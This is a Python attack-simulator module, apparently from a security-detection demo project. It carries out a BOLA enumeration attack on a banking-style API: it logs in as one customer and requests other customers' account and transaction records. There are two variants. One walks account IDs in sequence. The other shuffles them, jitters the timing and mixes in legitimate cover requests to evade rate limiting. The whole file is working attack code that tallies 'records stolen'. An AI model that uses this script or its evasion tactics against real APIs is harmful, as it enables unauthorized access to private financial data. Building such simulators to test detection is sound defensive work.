"""
BOLA Enumeration Attack — the hero demo attack.

Two variants:
1. Aggressive: Sequential account_id walk, 5 req/s — caught fast.
2. Stealthy: Random-order IDs, jittered timing, 1 req/4s, interleaved
   with legitimate own-account requests — proves we beat a rate limiter.

Usage:
    python -m simulator.attacks.bola_enumeration --target http://localhost:8080 --variant aggressive
    python -m simulator.attacks.bola_enumeration --target http://localhost:8080 --variant stealthy
"""
from __future__ import annotations

import argparse
import asyncio
import json
import random
import sys
import time
import uuid
from typing import Any

import httpx


JWT_SECRET = "sentra-demo-secret-key-2024"
RNG = random.Random(42)

# Attacker persona: a real customer who decides to explore
ATTACKER_USER = "user_005"
ATTACKER_PASSWORD = "password"
# The attacker owns accounts 1004-1005 (realistic for a customer with 2 accounts)
ATTACKER_OWN_ACCOUNTS = [1004, 1005]
# Accounts to enumerate (not theirs)
TARGET_ACCOUNTS_START = 1000
TARGET_ACCOUNTS_END = 1100


async def login(client: httpx.AsyncClient, target: str, username: str) -> str:
    """Authenticate and return the JWT token."""
    resp = await client.post(
        f"{target}/api/v1/auth/login",
        json={"username": username, "password": ATTACKER_PASSWORD},
    )
    resp.raise_for_status()
    return resp.json()["token"]


async def run_aggressive(
    client: httpx.AsyncClient,
    target: str,
    token: str,
    rate: float = 5.0,
    account_start: int = TARGET_ACCOUNTS_START,
    account_end: int = TARGET_ACCOUNTS_END,
    results: list[dict] | None = None,
) -> list[dict]:
    """
    Aggressive BOLA: Sequential ID walk at fixed rate.
    Walks account_id from start to end, hitting /transactions for each.
    """
    if results is None:
        results = []
    headers = {"Authorization": f"Bearer {token}"}
    delay = 1.0 / rate

    print(f"\n{'='*60}")
    print(f"  BOLA AGGRESSIVE — Walking accounts {account_start}→{account_end}")
    print(f"  Rate: {rate} req/s | Delay: {delay:.2f}s")
    print(f"{'='*60}\n")

    for account_id in range(account_start, account_end + 1):
        t0 = time.perf_counter()
        try:
            resp = await client.get(
                f"{target}/api/v1/accounts/{account_id}/transactions",
                headers=headers,
                params={"limit": "50"},
            )
            elapsed_ms = (time.perf_counter() - t0) * 1000
            result = {
                "event_id": uuid.uuid4().hex,
                "ts": time.time(),
                "account_id": account_id,
                "status": resp.status_code,
                "latency_ms": round(elapsed_ms, 2),
                "records": len(resp.json().get("data", [])) if resp.status_code == 200 else 0,
                "label": "BOLA",
                "variant": "aggressive",
                "is_own_account": account_id in ATTACKER_OWN_ACCOUNTS,
            }
            results.append(result)

            marker = "✓ OWN" if result["is_own_account"] else "✗ BOLA"
            status_str = f"{resp.status_code}"
            if resp.status_code == 403:
                status_str = "\033[91m403 BLOCKED\033[0m"
            elif resp.status_code == 429:
                status_str = "\033[93m429 THROTTLED\033[0m"
            elif resp.status_code == 200 and not result["is_own_account"]:
                status_str = "\033[92m200 EXFILTRATED\033[0m"

            print(f"  [{marker}] Account {account_id}: {status_str} "
                  f"({result['records']} records, {elapsed_ms:.1f}ms)")

        except httpx.HTTPError as e:
            print(f"  [ERR] Account {account_id}: {e}")
            results.append({
                "event_id": uuid.uuid4().hex,
                "ts": time.time(),
                "account_id": account_id,
                "status": 0,
                "latency_ms": (time.perf_counter() - t0) * 1000,
                "records": 0,
                "label": "BOLA",
                "variant": "aggressive",
                "error": str(e),
            })

        await asyncio.sleep(delay)

    return results


async def run_stealthy(
    client: httpx.AsyncClient,
    target: str,
    token: str,
    num_targets: int = 50,
    results: list[dict] | None = None,
) -> list[dict]:
    """
    Stealthy BOLA: Random-order IDs, jittered timing (1 req/2-6s),
    interleaved with legitimate own-account requests.
    This is what proves we beat a rate limiter.
    """
    if results is None:
        results = []
    headers = {"Authorization": f"Bearer {token}"}

    # Build target list: random subset of non-owned accounts
    all_target_ids = [
        aid for aid in range(TARGET_ACCOUNTS_START, TARGET_ACCOUNTS_END + 1)
        if aid not in ATTACKER_OWN_ACCOUNTS
    ]
    RNG.shuffle(all_target_ids)
    target_ids = all_target_ids[:num_targets]

    print(f"\n{'='*60}")
    print(f"  BOLA STEALTHY — {num_targets} random accounts, jittered timing")
    print(f"  Interleaved with legitimate own-account checks")
    print(f"{'='*60}\n")

    request_num = 0
    for i, target_account in enumerate(target_ids):
        # Every 2-4 attack requests, do a legitimate own-account check
        if RNG.random() < 0.35:
            own_acct = RNG.choice(ATTACKER_OWN_ACCOUNTS)
            endpoint = RNG.choice([
                f"/api/v1/accounts/{own_acct}",
                f"/api/v1/accounts/{own_acct}/transactions",
            ])
            t0 = time.perf_counter()
            try:
                resp = await client.get(f"{target}{endpoint}", headers=headers)
                elapsed_ms = (time.perf_counter() - t0) * 1000
                results.append({
                    "event_id": uuid.uuid4().hex,
                    "ts": time.time(),
                    "account_id": own_acct,
                    "status": resp.status_code,
                    "latency_ms": round(elapsed_ms, 2),
                    "records": 0,
                    "label": None,
                    "variant": "stealthy_cover",
                    "is_own_account": True,
                })
                print(f"  [COVER ] Account {own_acct}: {resp.status_code} (legitimate)")
            except httpx.HTTPError:
                pass
            await asyncio.sleep(RNG.uniform(1.0, 3.0))

        # The actual attack request
        # Vary the endpoint too — sometimes hit account detail, sometimes transactions
        if RNG.random() < 0.7:
            path = f"/api/v1/accounts/{target_account}/transactions"
        else:
            path = f"/api/v1/accounts/{target_account}"

        t0 = time.perf_counter()
        request_num += 1
        try:
            resp = await client.get(f"{target}{path}", headers=headers)
            elapsed_ms = (time.perf_counter() - t0) * 1000
            result = {
                "event_id": uuid.uuid4().hex,
                "ts": time.time(),
                "account_id": target_account,
                "status": resp.status_code,
                "latency_ms": round(elapsed_ms, 2),
                "records": len(resp.json().get("data", [])) if resp.status_code == 200 else 0,
                "label": "BOLA",
                "variant": "stealthy",
                "is_own_account": False,
            }
            results.append(result)

            status_str = f"{resp.status_code}"
            if resp.status_code == 403:
                status_str = "\033[91m403 BLOCKED\033[0m"
            elif resp.status_code == 429:
                status_str = "\033[93m429 THROTTLED\033[0m"
            elif resp.status_code == 200:
                status_str = "\033[92m200 EXFILTRATED\033[0m"

            print(f"  [ATTACK #{request_num:3d}] Account {target_account}: {status_str} "
                  f"({result['records']} records, {elapsed_ms:.1f}ms)")

        except httpx.HTTPError as e:
            print(f"  [ERR] Account {target_account}: {e}")

        # Jittered delay: 2-6 seconds (realistic human browsing)
        await asyncio.sleep(RNG.uniform(2.0, 6.0))

    return results


async def run(
    target: str = "http://localhost:8080",
    variant: str = "aggressive",
    rate: float = 5.0,
    duration: int = 60,
    output: str | None = None,
) -> dict[str, Any]:
    """
    Main entry point for the BOLA attack.
    Returns summary stats.
    """
    async with httpx.AsyncClient(timeout=30.0) as client:
        # Step 1: Login as attacker
        print(f"[*] Logging in as {ATTACKER_USER}...")
        token = await login(client, target, ATTACKER_USER)
        print(f"[*] Got token: {token[:50]}...")

        results: list[dict] = []

        if variant == "aggressive":
            # Calculate how many accounts to hit based on rate and duration
            num_accounts = min(int(rate * duration), TARGET_ACCOUNTS_END - TARGET_ACCOUNTS_START + 1)
            await run_aggressive(
                client, target, token,
                rate=rate,
                account_start=TARGET_ACCOUNTS_START,
                account_end=TARGET_ACCOUNTS_START + num_accounts - 1,
                results=results,
            )
        elif variant == "stealthy":
            await run_stealthy(
                client, target, token,
                num_targets=min(50, int(duration / 4)),
                results=results,
            )
        elif variant == "both":
            await run_aggressive(
                client, target, token,
                rate=rate,
                account_start=TARGET_ACCOUNTS_START,
                account_end=TARGET_ACCOUNTS_START + 20,
                results=results,
            )
            await run_stealthy(
                client, target, token,
                num_targets=30,
                results=results,
            )
        else:
            print(f"Unknown variant: {variant}")
            return {}

        # Summary
        total = len(results)
        attacks = [r for r in results if r.get("label") == "BOLA"]
        exfiltrated = [r for r in attacks if r.get("status") == 200]
        blocked = [r for r in attacks if r.get("status") == 403]
        throttled = [r for r in attacks if r.get("status") == 429]

        summary = {
            "attack": "BOLA Enumeration",
            "variant": variant,
            "total_requests": total,
            "attack_requests": len(attacks),
            "exfiltrated": len(exfiltrated),
            "blocked": len(blocked),
            "throttled": len(throttled),
            "records_stolen": sum(r.get("records", 0) for r in exfiltrated),
            "unique_accounts_hit": len(set(r["account_id"] for r in attacks)),
        }

        print(f"\n{'='*60}")
        print(f"  BOLA ENUMERATION RESULTS ({variant})")
        print(f"{'='*60}")
        print(f"  Total requests:       {summary['total_requests']}")
        print(f"  Attack requests:      {summary['attack_requests']}")
        print(f"  Exfiltrated (200):    {summary['exfiltrated']}")
        print(f"  Blocked (403):        {summary['blocked']}")
        print(f"  Throttled (429):      {summary['throttled']}")
        print(f"  Records stolen:       {summary['records_stolen']}")
        print(f"  Unique accounts hit:  {summary['unique_accounts_hit']}")
        print(f"{'='*60}\n")

        if output:
            with open(output, "w") as f:
                json.dump({"summary": summary, "events": results}, f, indent=2)
            print(f"  Results saved to {output}")

        return summary


def main():
    parser = argparse.ArgumentParser(description="BOLA Enumeration Attack Simulator")
    parser.add_argument("--target", default="http://localhost:8080", help="Target URL")
    parser.add_argument("--variant", default="aggressive",
                        choices=["aggressive", "stealthy", "both"],
                        help="Attack variant")
    parser.add_argument("--rate", type=float, default=5.0, help="Requests per second (aggressive)")
    parser.add_argument("--duration", type=int, default=60, help="Duration in seconds")
    parser.add_argument("--output", default=None, help="Output file for results JSON")
    args = parser.parse_args()

    asyncio.run(run(
        target=args.target,
        variant=args.variant,
        rate=args.rate,
        duration=args.duration,
        output=args.output,
    ))


if __name__ == "__main__":
    main()
